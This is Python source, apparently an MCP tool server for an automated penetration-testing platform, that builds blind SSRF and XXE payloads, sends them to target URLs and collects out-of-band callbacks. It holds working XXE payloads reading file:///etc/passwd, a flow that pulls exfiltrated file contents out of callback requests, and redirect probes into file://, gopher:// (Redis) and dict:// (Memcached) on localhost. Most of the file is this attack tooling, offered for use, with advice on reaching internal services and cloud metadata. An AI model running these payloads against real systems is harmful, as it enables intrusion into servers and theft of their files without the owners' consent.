        '<xml>&xxe;</xml>\n',
        "有回显 XXE（不是盲的）：文件内容直接出现在响应体里，" + str(file_target))
    add("xxe_blind_param",
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<!DOCTYPE xml [<!ENTITY % xxe SYSTEM "' + base + '/xxe">%xxe;]>\n'
        '<xml>test</xml>\n',
        "只回连不外带：外部 DTD 被禁、但允许参数实体时用（文档体不引用实体，"
        "展开 %xxe; 本身就会触发取回连 URL）")
    add("xxe_oob",
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<!DOCTYPE xml [<!ENTITY xxe SYSTEM "' + base + '/xxe">]>\n'
        '<xml>&xxe;</xml>\n',
        "实体直接指向回连 URL：解析器会来取一次（响应体里是回连内容）")
    return items

def render_payload_text(session, items, wait_hint=True):
    lines = []
    lines.append("会话 %s（标签 %s）已就绪，token=%s" % (
        session["id"], session.get("label") or "-", session["token"]))
    lines.append("监听端口: %s" % ", ".join(str(p) for p in (_listener_state["ports"] or PORTS)))
    host = detect_public_host()
    if is_private_ip(host):
        lines.append("")
        lines.append("⚠ 回连主机探测到内网地址 %s，但本机公网 IP 是 NAT 映射，目标从公网连不到。" % host)
        lines.append("  请先在 %s 写入 OOB_PUBLIC_HOST=<本机公网IP>，再重建会话。" % CONF_PATH)
    lines.append("")
    lines.append("载荷（每个变体 tag 不同，命中后可从 path 第三段反查）:")
    for it in items:
        lines.append("- %-16s %s" % (it["variant"], it["callback_url"]))
        if it["note"]:
            lines.append("  └ %s" % it["note"])
    if wait_hint:
        lines.append("")
        lines.append("把载荷注入目标参数后，立即调用 oob_wait(session_id=\"%s\") 等待回连。" % session["id"])
        lines.append("未回连不代表不存在漏洞（可能目标不出网/被拦），可换变体或改用内网探测手法再审。")
    return "\n".join(lines)


# ---------------------------------------------------------------------------
# 工具实现
# ---------------------------------------------------------------------------

def tool_new_session(args):
    label = str(args.get("label") or "").strip()[:64]
    note = str(args.get("note") or "").strip()[:200]
    extra = args.get("extra_hosts")
    if isinstance(extra, str):
        extra = [x.strip() for x in re.split(r"[,\n]", extra) if x.strip()]
    if not isinstance(extra, list):
        extra = []
    extra = [str(x)[:100] for x in extra][:5]

    init_db()
    sid = new_session_id()
    token = new_token()
    conn = db()
    try:
        conn.execute(
            "INSERT INTO sessions(id,token,label,note,created_at,extra_hosts) VALUES (?,?,?,?,?,?)",
            (sid, token, label or None, note or None, now_ts(), json.dumps(extra)),
        )
        conn.commit()
    finally:
        conn.close()

    session = {"id": sid, "token": token, "label": label}
    items = build_payloads(token, extra_hosts=extra)
    log("新建会话 %s label=%s" % (sid, label or "-"))
    return render_payload_text(session, items), False


def tool_payloads(args):
    sid = str(args.get("session_id") or "").strip()
    if not sid:
        raise ToolError("缺少 session_id，请先调用 oob_new_session")
    init_db()
    conn = db()
    try:
        row = conn.execute("SELECT * FROM sessions WHERE id=?", (sid,)).fetchone()
    finally:
        conn.close()
    if not row:
        raise ToolError("会话 %s 不存在" % sid)

    variant_set = str(args.get("variant_set") or "full").strip().lower()
    if variant_set not in ("full", "bypass", "minimal"):
        variant_set = "full"
    extra = []
    try:
        extra = json.loads(row["extra_hosts"] or "[]")
    except Exception:
        extra = []
    kind = str(args.get("kind") or "ssrf").strip().lower()
    if kind == "xxe":
        file_target = str(args.get("file") or "file:///etc/passwd").strip()[:200]
        items = build_xxe_payloads(row["token"], file_target, variant_set=variant_set)
    else:
        items = build_payloads(row["token"], extra_hosts=extra, variant_set=variant_set)
        if variant_set == "minimal":
            items = items[:1]
    return render_payload_text({"id": row["id"], "token": row["token"],
                                "label": row["label"]}, items), False


def _hit_row_to_line(r):
    return "  [%d] %s %s %s  ← %s%s" % (
        r["id"], fmt_ts(r["ts"]), r["method"], brief(r["path"], 60),
        r["remote_ip"], (" / " + r["variant"]) if r["variant"] else "")


def tool_wait(args):
    sid = str(args.get("session_id") or "").strip()
    if not sid:
        raise ToolError("缺少 session_id")
    timeout = as_int(args.get("timeout"), DEFAULT_WAIT, 1, MAX_WAIT)
    after_id = as_int(args.get("after_hit_id"), 0, 0, 2 ** 31)
    init_db()
    conn = db()
    try:
        sess = conn.execute("SELECT * FROM sessions WHERE id=?", (sid,)).fetchone()
        if not sess:
            raise ToolError("会话 %s 不存在" % sid)
        base = conn.execute(
            "SELECT COUNT(*) FROM hits WHERE session_id=?", (sid,)
        ).fetchone()[0]
    finally:
        conn.close()

    deadline = now_ts() + timeout
    while True:
        conn = db()
        try:
            rows = conn.execute(
                "SELECT * FROM hits WHERE session_id=? AND id>? ORDER BY id LIMIT 20",
                (sid, after_id),
            ).fetchall()
        finally:
            conn.close()
        if rows:
            lines = ["✅ 收到回连：%d 条命中（会话 %s）" % (len(rows), sid), ""]
            for r in rows:
                lines.append("命中 #%d" % r["id"])
                lines.append("  时间      : %s" % fmt_ts(r["ts"]))
                lines.append("  请求      : %s %s%s" % (
                    r["method"], r["path"], ("?" + r["query"]) if r["query"] else ""))
                lines.append("  Host      : %s" % (r["host"] or "-"))
                lines.append("  来源 IP   : %s:%s" % (r["remote_ip"], r["remote_port"]))
                lines.append("  UA        : %s" % brief(r["ua"], 120))
                if r["variant"]:
                    lines.append("  命中变体  : %s" % r["variant"])
                if r["body_len"]:
                    lines.append("  请求体    : %s" % brief(r["body"], 200))
                lines.append("")
            lines.append("判定要点:")
            rip = rows[0]["remote_ip"] or ""
            if is_private_ip(rip):
                lines.append("- 来源 IP 属于内网段，说明请求由目标所在内网的主机代发（典型的 SSRF 内网穿透）。")
            else:
                lines.append("- 来源 IP 为 %s，请与目标出口 IP 比对，确认是本目标发起的。" % rip)
            tag = rows[0]["variant"]
            if tag and tag != "baseline":
                lines.append("- 穿透的是 %s 变体，说明目标该处的 IP/协议校验存在绕过空间。" % tag)
            lines.append("- 结论：带外信道已确证目标可向外发起请求。如命中内容含内网探测结果，可直接升级为 SSRF 定级。")
            return "\n".join(lines), False

        if now_ts() >= deadline:
            conn = db()
            try:
                total = conn.execute(
                    "SELECT COUNT(*) FROM hits WHERE session_id=?", (sid,)
                ).fetchone()[0]
            finally:
                conn.close()
            lines = [
                "⏳ 等待 %ds 未收到回连（会话 %s，等待前已有 %d 条命中，当前共 %d 条）。" % (
                    timeout, sid, base, total),
                "",
                "这不等于漏洞不存在，常见原因：",
                "1. 目标不出网 / 出网被防火墙或代理拦截；",
                "2. 目标只做 DNS 解析不发 HTTP（本信道看不到，需改用 DNS 型回连）；",
                "3. 载荷被 WAF 或参数校验拦下 —— 换 oob_payloads 里的其他变体重试；",
                "4. 请求是异步的（队列/定时任务/回调），需要更长时间：调大 timeout 再来一次。",
                "",
                "可继续：oob_payloads(session_id=\"%s\") 取更多绕过变体，或 oob_hits 查看已有命中。" % sid,
            ]
            return "\n".join(lines), False

        time.sleep(0.25)


# ---------------------------------------------------------------------------
# oob_probe：盲 SSRF / 盲 XXE 的端到端探测
# ---------------------------------------------------------------------------
#
# 为什么要单独做这个工具：手工流程是「建会话 → 抄载荷 → 自己拼请求 → 自己等回连」，
# 载荷本身还容易写错（XXE 尤其：外部 DTD 要我们托管、参数实体的写法有讲究）。
# 这里一步做完：建会话 → 生成对应形态的载荷 → **用任务的出口代理**把请求打出去
# → 等回连 → 回连里取外带数据 + 判定来源 IP 是否内网 → 给出结论和原始请求/响应。

def _outbound_proxy():
    """取任务出口代理。MCP 子进程的 env 里带 HTTP_PROXY/ALL_PROXY/ARTEX_EGRESS_PROXY
    （ARTEX 按任务注入，见 server/assembly.go）—— 不显式走它，就会从 VPS 本机 IP
    直连出去，对绑了 VPN 的任务等于用错出口。"""
    raw = (os.environ.get("ARTEX_EGRESS_PROXY") or os.environ.get("ALL_PROXY")
           or os.environ.get("HTTPS_PROXY") or os.environ.get("HTTP_PROXY") or "").strip()
    if not raw:
        return None, ""
    if "://" not in raw:
        raw = "http://" + raw
    return {"http": raw, "https": raw}, raw


def _ca_bundle():
    """请求目标的 TLS 校验：把平台自己的 MITM CA 追加到系统 CA 之后。

    任务流量通常经过录制代理（MITM），目标证书是平台签发的；只用系统 CA 会校验失败，
    只用 MITM CA 又会让公网站点全部失败——所以要合并。"""
    ca = "/opt/artex/data/traffic/_ca/mitmproxy-ca-cert.pem"
    bundle = "/tmp/oob-ca-bundle.pem"
    try:
        if os.path.exists(ca):
            if not os.path.exists(bundle):
                with open(bundle, "wb") as out:
                    for src in ("/etc/ssl/certs/ca-certificates.crt", ca):
                        if os.path.exists(src):
                            with open(src, "rb") as f:
                                out.write(f.read())
                            out.write(b"\n")
            if os.path.exists(bundle):
                return bundle
    except Exception:
        pass
    return True


def _http_send(method, url, headers, body, timeout=25):
    """按任务出口代理发一次请求。返回 (请求描述, 响应信息, 错误)。"""
    import requests
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

    proxies, proxy_desc = _outbound_proxy()
    req_headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                                 "AppleWebKit/537.36 (KHTML, like Gecko) "
                                 "Chrome/120.0.0.0 Safari/537.36"}
    for k, v in (headers or {}).items():
        req_headers[str(k)] = str(v)

    data = body.encode("utf-8", "replace") if body else None
    req_desc = ["%s %s" % (method, url)]
    for k, v in req_headers.items():
        req_desc.append("%s: %s" % (k, v))
    if data:
        req_desc.append("")
        req_desc.append(body)

    try:
        resp = requests.request(
            method, url, data=data, headers=req_headers, proxies=proxies,
            timeout=timeout, allow_redirects=False, verify=_ca_bundle(),
        )
        info = {
            "status": resp.status_code,
            "reason": resp.reason or "",
            "headers": dict(resp.headers),
            "body": resp.text or "",
            "location": resp.headers.get("Location", ""),
        }
        return "\n".join(req_desc), info, None
    except Exception as e:
        return "\n".join(req_desc), None, ("%s: %s" % (type(e).__name__, e))


def _exfil_from_hit(row):
    """从回连记录里取出外带出来的数据（盲 XXE 的文件内容走 /exfil?d=...）。"""
    try:
        path = (row["path"] or "")
        query = (row["query"] or "")
        if "/exfil" not in path:
            return None
        qs = urllib.parse.parse_qs(query)
        for key in ("d", "data", "file", "content"):
            if qs.get(key):
                return urllib.parse.unquote(qs[key][0])
        return query
    except Exception:
        return None


def _wait_hits(sid, timeout):
    """等回连。返回命中的 row 列表。"""
    deadline = now_ts() + timeout
    while True:
        conn = db()
        try:
            rows = conn.execute(
                "SELECT * FROM hits WHERE session_id=? ORDER BY id LIMIT 50", (sid,)
            ).fetchall()
        finally:
            conn.close()
        if rows:
            return rows
        if now_ts() >= deadline:
            return []
        time.sleep(0.25)


def _probe_send(kind, url, method, headers, body, payload_variant, token):
    """组装载荷 + 按任务出口代理发一次请求。返回 (sent_url, headers, body, req_desc, info, err)。"""
    sent_url = url
    req_headers = {}
    if kind == "xxe":
        items = build_xxe_payloads(token, body.get("file_target"),
                                    variant_set="full")
        pick = items[0]
        for it in items:
            if it["variant"] == payload_variant:
                pick = it
                break
        payload = pick["body"]
        tpl = body.get("body_template") or ""
        req_body = tpl.replace("{{payload}}", payload) if tpl else payload
        req_headers["Content-Type"] = "text/xml"
        for k, v in (body.get("headers") or {}).items():
            req_headers[str(k)] = str(v)
    else:
        req_body = None
        items = build_payloads(token, variant_set="minimal")
        pick = items[0]
        for it in items:
            if payload_variant and it["variant"] == payload_variant:
                pick = it
                break
        cb = pick["callback_url"]
        param = (body.get("param") or "").strip()
        if param:
            if method in ("GET", "HEAD", "DELETE"):
                sep = "&" if "?" in sent_url else "?"
                sent_url += sep + urllib.parse.quote(param, safe="") + "=" + \
                    urllib.parse.quote(cb, safe="")
            else:
                req_body = urllib.parse.quote(param, safe="") + "=" + \
                    urllib.parse.quote(cb, safe="")
                req_headers["Content-Type"] = "application/x-www-form-urlencoded"
        else:
            sep = "&" if "?" in sent_url else "?"
            sent_url += sep + "url=" + urllib.parse.quote(cb, safe="")
        for k, v in (body.get("headers") or {}).items():
            req_headers[str(k)] = str(v)
    req_desc, info, err = _http_send(method, sent_url, req_headers, req_body)
    return sent_url, req_headers, req_body, pick, req_desc, info, err


def _probe_analyze(hits, resp_body, token):
    """从回连里还原结论。"""
    exfil = None
    saw_dtd = False
    for r in hits:
        if (r["path"] or "").endswith(".dtd"):
            saw_dtd = True
        d = _exfil_from_hit(r)
        if d and exfil is None:
            exfil = d
    inband = token[:8] in (resp_body or "")
    return {"exfil": exfil, "saw_dtd": saw_dtd, "inband": inband}


def tool_probe(args):
    """盲 SSRF / 盲 XXE 的端到端探测：建会话 → 组载荷 → 打出去 → 等回连 → 出结论。"""
    kind = str(args.get("kind") or "ssrf").strip().lower()
    if kind not in ("ssrf", "xxe"):
        raise ToolError("kind 只能是 ssrf（盲 SSRF）或 xxe（盲 XXE）")
    url = str(args.get("url") or "").strip()
    if not url:
        raise ToolError("缺少 url（要打的目标接口地址）")
    method = str(args.get("method") or ("POST" if kind == "xxe" else "GET")).strip().upper()
    if method not in ("GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"):
        raise ToolError("method 只支持 GET/POST/PUT/PATCH/DELETE/HEAD/OPTIONS")
    headers = args.get("headers") if isinstance(args.get("headers"), dict) else {}
    param = str(args.get("param") or "").strip()
    body_template = str(args.get("body_template") or "")
    file_target = str(args.get("file") or "file:///etc/passwd").strip()[:200]
    exfil_encoding = str(args.get("exfil_encoding") or "raw").strip().lower()
    if exfil_encoding not in ("raw", "php_base64"):
        raise ToolError("exfil_encoding 只能是 raw 或 php_base64")
    if exfil_encoding == "php_base64":
        path = file_target
        if path.startswith("file://"):
            path = path[len("file://"):]
        file_target = "php://filter/convert.base64-encode/resource=" + path
    timeout = as_int(args.get("timeout"), 30, 1, MAX_WAIT)
    label = str(args.get("label") or ("%s-%s" % (kind, url[:40]))).strip()[:64]
    note = str(args.get("note") or "").strip()[:200]
    want_variant = str(args.get("variant") or "").strip()

    if kind == "xxe":
        # 依次试这些形态：先要"文件内容"，退而求其次确认"盲 XXE 成立"。
        plan = [want_variant] if want_variant else [
            "xxe_blind_dtd", "xxe_blind_param", "xxe_oob", "xxe_inband"]
    else:
        plan = [want_variant] if want_variant else ["baseline"]

    init_db()
    lines = []
    lines.append("【%s 探测】目标 %s %s" % ("盲 XXE" if kind == "xxe" else "盲 SSRF",
                                         method, url))
    proxies, proxy_desc = _outbound_proxy()
    lines.append("出口代理: %s" % (proxy_desc or "无（直连本机 IP）"))
    lines.append("")

    attempts = []
    winner = None
    for idx, variant in enumerate(plan):
        sid = new_session_id()
        token = new_token()
        conn = db()
        try:
            conn.execute(
                "INSERT INTO sessions(id,token,label,note,created_at,extra_hosts) "
                "VALUES (?,?,?,?,?,?)",
                (sid, token, label or None, note or None, now_ts(), json.dumps([])))
            conn.commit()
        finally:
            conn.close()

        body_arg = {"headers": headers, "param": param, "body_template": body_template,
                    "file_target": file_target}
        sent_url, req_headers, req_body, pick, req_desc, info, err = _probe_send(
            kind, url, method, headers, body_arg, variant, token)

        wait = timeout if idx == 0 else max(8, min(timeout, 20))
        hits = [] if err else _wait_hits(sid, wait)
        resp_body = (info or {}).get("body") or ""
        an = _probe_analyze(hits, resp_body, token)
        attempts.append({
            "variant": variant, "sid": sid, "url": sent_url, "req": req_desc,
            "info": info, "err": err, "hits": hits, "resp_body": resp_body, **an,
        })

        if err:
            lines.append("── 形态 %s：请求失败 ──" % variant)
            lines.append(req_desc)
            lines.append("错误: %s" % err)
            lines.append("")
            continue

        lines.append("── 形态 %s（会话 %s）──" % (variant, sid))
        lines.append(req_desc)
        lines.append("")
        lines.append("响应: HTTP %s %s%s" % (
            (info or {}).get("status"), (info or {}).get("reason", ""),
            ("  Location: %s" % info["location"]) if info.get("location") else ""))
        if resp_body:
            lines.append("响应体(前 1200 字):")
            lines.append(resp_body[:1200])
        lines.append("等待回连 %ds → %s" % (wait, ("收到 %d 条" % len(hits))
                                            if hits else "无回连"))
        for r in hits:
            lines.append("  #%d %s %s ← %s" % (r["id"], r["method"],
                                               brief(r["path"], 70), r["remote_ip"]))
        if an["exfil"]:
            lines.append("外带数据: %s" % brief(an["exfil"], 300))
        lines.append("")

        # 判定是否拿到结果：外带数据 > 盲回连 > 有回显
        if an["exfil"] or an["inband"] or hits:
            winner = attempts[-1]
            break

    if not attempts:
        return "没有可执行的探测形态", False

    best = winner or attempts[-1]
    hits = best["hits"]
    resp_body = best["resp_body"]
    rip = hits[0]["remote_ip"] if hits else ""

    lines.append("── 判定 ──")
    if best["err"]:
        lines.append("请求没打出去（%s）——先看目标地址/出口代理/参数是否正确。" % best["err"])
    elif best["exfil"]:
        lines.append("- **外带数据（盲 XXE 取到的文件内容）**:")
        for ln in str(best["exfil"])[:2000].splitlines():
            lines.append("    %s" % ln)
        lines.append("- 结论：盲 XXE 成立，且文件内容已外带成功。")
    elif best["saw_dtd"]:
        lines.append("- 解析器来取了外部 DTD → 确认存在外部实体解析（盲 XXE 成立）。")
        lines.append("- 但没拿到外带数据：该解析器不支持在实体值里展开参数实体"
                     "（Java Xerces 就是这样），外带数据这条路走不通。"
                     "可换：xxe_inband（有回显，文件内容会出现在响应体里）、"
                     "或 exfil_encoding=php_base64（PHP 目标）。")
    elif hits:
        if kind == "xxe":
            lines.append("- 收到回连 → 盲 XXE 成立（目标确实发起了外部请求）。")
            lines.append("- 没拿到外带数据：换 exfil_encoding=php_base64，或改用 xxe_inband。")
        else:
            lines.append("- 收到回连 → 盲 SSRF 成立（目标确实发起了外部请求）。")
            lines.append("- 没拿到响应内容：这是**盲** SSRF（回连只能证明能出网）。"
                         "若响应体里有会话标记则是**有回显型**，把参数换成内网地址"
                         "再打一次就能直接读内网内容；否则用 oob_capability 看这个"
                         "客户端能否跟随跳转/读取大响应，再考虑 gopher 走私。")
    elif best["inband"]:
        lines.append("- 响应体里出现了会话标记 → 有回显型带外请求，结论成立。")
    else:
        lines.append("- %d 秒内没有回连。常见原因：目标不出网/出网被拦；只做 DNS 解析不发 HTTP；"
                     "载荷被 WAF 拦下；请求是异步的（调大 timeout）。" % timeout)
    if rip and is_private_ip(rip):
        lines.append("- 来源 IP %s 属于**内网段** → 请求由目标所在内网的主机代发，"
                     "典型的 SSRF 内网穿透。" % rip)
    elif rip:
        lines.append("- 来源 IP %s（公网段）→ 请与目标出口 IP 比对，确认是本目标发起。" % rip)
    if kind == "ssrf" and hits:
        lines.append("- 结论：带外信道已确证目标可出网发起请求，盲 SSRF 成立。")
        lines.append("- 想读内网内容：响应体里若有会话标记（有回显），把参数换成内网地址"
                     "再打一次；否则用 oob_capability 看这个客户端能否跟随跳转/读取大响应。")
    lines.append("")
    lines.append("证据整理（填漏洞条目用）:")
    lines.append("  目标: %s %s" % (method, best["url"]))
    if hits:
        lines.append("  回连: %s" % ", ".join("#%d %s" % (r["id"], brief(r["path"], 60))
                                          for r in hits[:5]))
        lines.append("  来源 IP: %s" % rip)
    lines.append("  会话: %s" % best["sid"])
    return "\n".join(lines), False


def tool_hits(args):
    sid = str(args.get("session_id") or "").strip()
    limit = as_int(args.get("limit"), 30, 1, 200)
    init_db()
    conn = db()
    try:
        if sid:
            rows = conn.execute(
                "SELECT * FROM hits WHERE session_id=? ORDER BY id DESC LIMIT ?", (sid, limit)
            ).fetchall()
        else:
            rows = conn.execute(
                "SELECT * FROM hits ORDER BY id DESC LIMIT ?", (limit,)
            ).fetchall()
    finally:
        conn.close()
    if not rows:
        return "暂无命中。", False
    lines = ["最近 %d 条命中：" % len(rows), ""]
    for r in rows:
        lines.append(_hit_row_to_line(r))
    lines.append("")
    lines.append("查看单条完整请求头/请求体：oob_hit_detail(hit_id=N)")
    return "\n".join(lines), False


def tool_hit_detail(args):
    hid = as_int(args.get("hit_id"), 0, 0, 2 ** 31)
    if not hid:
        raise ToolError("缺少 hit_id")
    init_db()
    conn = db()
    try:
        r = conn.execute("SELECT * FROM hits WHERE id=?", (hid,)).fetchone()
    finally:
        conn.close()
    if not r:
        raise ToolError("命中 #%d 不存在" % hid)
    lines = [
        "命中 #%d（会话 %s）" % (r["id"], r["session_id"]),
        "时间      : %s" % fmt_ts(r["ts"]),
        "请求行    : %s %s%s HTTP/1.1" % (
            r["method"], r["path"], ("?" + r["query"]) if r["query"] else ""),
        "Host      : %s" % (r["host"] or "-"),
        "来源      : %s:%s" % (r["remote_ip"], r["remote_port"]),
        "变体      : %s" % (r["variant"] or "-"),
        "",
        "请求头:",
    ]
    try:
        hdrs = json.loads(r["headers"] or "{}")
        for k, v in hdrs.items():
            lines.append("  %s: %s" % (k, v))
    except Exception:
        lines.append("  (解析失败)")
    lines.append("")
    lines.append("请求体（%d 字节%s）:" % (
        r["body_len"] or 0, "，已截断" if r["truncated"] else ""))
    lines.append(r["body"] if r["body"] else "  (空)")
    return "\n".join(lines), False


def tool_status(args):
    init_db()
    conn = db()
    try:
        sess = conn.execute(
            "SELECT s.*, (SELECT COUNT(*) FROM hits h WHERE h.session_id=s.id) AS n "
            "FROM sessions s ORDER BY s.created_at DESC LIMIT 15"
        ).fetchall()
        total_hits = conn.execute("SELECT COUNT(*) FROM hits").fetchone()[0]
    finally:
        conn.close()

    lines = []
    ports_now, owner = listener_ports()
    lines.append("监听端口 : %s（%s）" % (
        ", ".join(str(p) for p in ports_now) or "无", owner))
    if owner != "本进程" and ports_now:
        lines.append("本进程   : 降级为只读，收包由常驻监听器负责，功能正常")
    if _listener_state["failed"] and owner == "本进程":
        lines.append("绑定失败 : %s（被其他实例占用，稍后会自动接管）" %
                     ", ".join("%d(%s)" % (p, brief(e, 40)) for p, e in _listener_state["failed"]))
    lines.append("回连主机 : %s" % detect_public_host())
    lines.append("请求统计 : 总收 %d 次，其中无 token 噪音 %d 次" % (
        _listener_state["total"], _listener_state["noise"]))
    lines.append("累计命中 : %d 条" % total_hits)
    try:
        import shutil
        du = shutil.disk_usage("/")
        lines.append("磁盘     : 已用 %.1f%%，剩 %.1fG" % (
            100.0 * du.used / du.total, du.free / float(1 << 30)))
    except Exception:
        pass
    lines.append("")
    if not sess:
        lines.append("暂无会话。用 oob_new_session 开始。")
        return "\n".join(lines), False
    lines.append("会话列表（最近 15 个）:")
    for s in sess:
        state = "已关闭" if s["closed_at"] else "活跃"
        lines.append("  %s  %s  %-16s 命中 %d  %s" % (
            s["id"], fmt_ts(s["created_at"]), brief(s["label"] or "-", 16),
            s["n"], state))
    return "\n".join(lines), False


def tool_close(args):
    sid = str(args.get("session_id") or "").strip()
    if not sid:
        raise ToolError("缺少 session_id")
    init_db()
    conn = db()
    try:
        n = conn.execute(
            "UPDATE sessions SET closed_at=? WHERE id=? AND closed_at IS NULL", (now_ts(), sid)
        ).rowcount
        conn.commit()
        hits = conn.execute("SELECT COUNT(*) FROM hits WHERE session_id=?", (sid,)).fetchone()[0]
    finally:
        conn.close()
    if not n:
        return "会话 %s 不存在或已关闭。" % sid, False
    return "会话 %s 已关闭（共记录 %d 条命中）。关闭后该 token 的回连不再入库。" % (sid, hits), False


def assess_capability(session_id):
    """从命中记录里还原回连方的能力证据。

    返回 (等级, 证据字典, 结论文本)。等级越高说明这个回连能做的事越多。
    """
    init_db()
    conn = db()
    try:
        rows = conn.execute(
            "SELECT variant, method, headers, path FROM hits WHERE session_id=?", (session_id,)
        ).fetchall()
    finally:
        conn.close()

    variants = set()
    auth_seen = False
    weak = False          # 早期 payload 的回连（与能力探测无关）
    for r in rows:
        v = (r["variant"] or "").strip()
        if v.startswith("cap_"):
            variants.add(v)
            if v == "cap_a3":
                try:
                    h = json.loads(r["headers"] or "{}")
                except Exception:
                    h = {}
                if any(k.lower() == "authorization" for k in h):
                    auth_seen = True
        elif v:
            weak = True

    ev = {
        "reach": weak or bool(variants),   # L1 能出网
        "follow_1": "cap_a2" in variants,  # L2 跟随一次 302
        "follow_2": "cap_a3" in variants,  # L3 连续跟随
        "auth_retry": auth_seen,           # L4 遇 401 带凭据重试
        "big_body": "cap_a4" in variants,  # L5 接受 1MB 响应
        "xproto_issued": "cap_file" in variants or "cap_gopher" in variants,
    }

    if not ev["reach"]:
        level, verdict = 0, "尚无回连证据。"
    elif ev["big_body"]:
        level = 5
        verdict = ("回连方可跟随重定向、处理认证挑战并完整接收大响应（L5）。"
                   "这属于「渲染型客户端」，不只是盲探测——具备把内网响应内容带回给攻击者的条件，"
                   "可按「有回显 SSRF」尝试读取内网服务与云元数据。")
    elif ev["follow_2"]:
        level = 4
        verdict = ("回连方可链式跟随重定向（L4），说明它按 URL 语义解析并自动跳转，"
                   "可被诱导访问我们指定的任意 http 下一跳；内网探测能力明显强于盲 SSRF。")
    elif ev["follow_1"]:
        level = 3
        verdict = ("回连方会跟随一次重定向（L3），但未走完链条——可能限制跳转次数或跨路径校验。")
    elif weak:
        level = 1
        verdict = ("仅观测到单向回连（L1）：能发起 HTTP 请求，但未跟随重定向。"
                   "属于典型盲 SSRF——能证明目标可出网/可被诱导发起请求，"
                   "但拿不到响应内容，无法据此读取目标本地文件。")
    else:
        level = 0
        verdict = "只有能力探测请求，尚未收到普通载荷回连。"

    return level, ev, verdict


LEVEL_NAMES = {
    0: "L0 无回连",
    1: "L1 单向回连（盲）",
    3: "L3 跟随一次重定向",
    4: "L4 链式跟随重定向",
    5: "L5 渲染型（可用大响应）",
}


def tool_capability(args):
    """生成能力探测载荷，并给出当前已观测到的能力等级。"""
    sid = str(args.get("session_id") or "").strip()
    if not sid:
        raise ToolError("缺少 session_id")
    init_db()
    conn = db()
    try:
        row = conn.execute("SELECT * FROM sessions WHERE id=?", (sid,)).fetchone()
    finally:
        conn.close()
    if not row:
        raise ToolError("会话 %s 不存在" % sid)

    host = detect_public_host()
    _lp, _ = listener_ports()
    port = (_lp or PORTS)[0]
    base = "http://%s:%d/t/%s/cap_" % (host, port, row["token"])
    level, ev, verdict = assess_capability(sid)

    lines = ["能力探测（会话 %s）" % sid, ""]
    lines.append("注入顺序：只需把下面第一条注入目标参数，后面几跳会由目标自己的重定向跟随自动完成。")
    lines.append("")
    lines.append("① 自动链（测跟随/认证/大响应）：")
    lines.append("   %sa1" % base)
    lines.append("   → 目标若跟随，会自动依次请求 a2 → a3(401) → a4(1MB)")
    lines.append("")
    lines.append("② 跨协议跃迁（需手动注入，用于测 file:// / gopher:// / dict:// 是否被放行）：")
    lines.append("   %sfile      → 302 到 file:///etc/passwd" % base)
    lines.append("   %sgopher    → 302 到 gopher://127.0.0.1:6379/_PING" % base)
    lines.append("   %sdict      → 302 到 dict://127.0.0.1:11211/stats" % base)
    lines.append("   注意：跨协议跳转目标通常不会回连，收不到属正常——它只能证明「我们给了这个跳转」，")
    lines.append("   无法证明目标读成功。要确认 file:// 实际可读，必须有回显通道或 Windows UNC 侧信道。")
    lines.append("")
    lines.append("③ 当前证据：")
    lines.append("   出网回连     : %s" % ("✓" if ev["reach"] else "✗"))
    lines.append("   跟随一次 302 : %s" % ("✓" if ev["follow_1"] else "✗"))
    lines.append("   链式跟随     : %s" % ("✓" if ev["follow_2"] else "✗"))
    lines.append("   带认证重试   : %s" % ("✓" if ev["auth_retry"] else "✗"))
    lines.append("   接受 1MB 响应: %s" % ("✓" if ev["big_body"] else "✗"))
    lines.append("")
    lines.append("④ 判定：%s" % LEVEL_NAMES.get(level, "L%d" % level))
    lines.append("   %s" % verdict)
    return "\n".join(lines), False


def tool_selftest(args):
    """自检：库可写、端口在听、本机能从公网地址打回自己。"""
    init_db()
    lines = ["OOB 自检", ""]

    # 1. 库
    try:
        conn = db()
        try:
            conn.execute("SELECT COUNT(*) FROM hits").fetchone()
        finally:
            conn.close()
        lines.append("✓ SQLite 可读写: %s" % DB_PATH)
    except Exception as e:
        lines.append("✗ SQLite 异常: %s" % e)

    # 2. 端口监听
    _ports, _owner = listener_ports()
    if _ports:
        if _owner == "本进程":
            lines.append("✓ 监听中: %s" % ", ".join(str(p) for p in _ports))
        else:
            lines.append("✓ 监听正常: %s（由%s提供，本进程只读）" % (
                ", ".join(str(p) for p in _ports), _owner))
    else:
        lines.append("✗ 无端口在听，检查 OOB_PORTS 与 oob-listen.service 状态")

    # 3. 公网回连自测：从本机用公网地址打自己
    import urllib.request
    sid = new_session_id()
    token = new_token()
    conn = db()
    try:
        conn.execute(
            "INSERT INTO sessions(id,token,label,note,created_at,extra_hosts) VALUES (?,?,?,?,?,?)",
            (sid, token, "__selftest__", None, now_ts(), "[]"),
        )
        conn.commit()
    finally:
        conn.close()

    host = detect_public_host()
    ports_now = _ports or PORTS
    ok_any = False

    if is_private_ip(host):
        lines.append("⚠ 回连主机探测为内网地址 %s（本机公网 IP 为 NAT 映射）" % host)
        lines.append("  → 载荷里的 IP 目标连不到，必须在 %s 写入 OOB_PUBLIC_HOST=<公网IP>" % CONF_PATH)
        # 至少验证监听本身是通的
        for port in ports_now:
            url = "http://127.0.0.1:%d/t/%s/selftest" % (port, token)
            try:
                with urllib.request.urlopen(
                        urllib.request.Request(url, headers={"User-Agent": "oob-selftest/1.0"}),
                        timeout=5) as resp:
                    resp.read(64)
                ok_any = True
                lines.append("✓ 本地监听可达: 127.0.0.1:%d" % port)
            except Exception as e:
                lines.append("✗ 本地监听不可达: 127.0.0.1:%d (%s)" % (port, brief(e, 80)))
    else:
        for port in ports_now:
            url = "http://%s:%d/t/%s/selftest" % (host, port, token)
            try:
                req = urllib.request.Request(url, headers={"User-Agent": "oob-selftest/1.0"})
                with urllib.request.urlopen(req, timeout=6) as resp:
                    resp.read(64)
                ok_any = True
                lines.append("✓ 公网地址可达: %s" % url)
            except Exception as e:
                lines.append("✗ 公网地址不可达: %s (%s)" % (url, brief(e, 80)))

    time.sleep(0.4)
    conn = db()
    try:
        n = conn.execute("SELECT COUNT(*) FROM hits WHERE session_id=?", (sid,)).fetchone()[0]
        conn.execute("DELETE FROM hits WHERE session_id=?", (sid,))
        conn.execute("DELETE FROM sessions WHERE id=?", (sid,))
        conn.commit()
    finally:
        conn.close()
    if n:
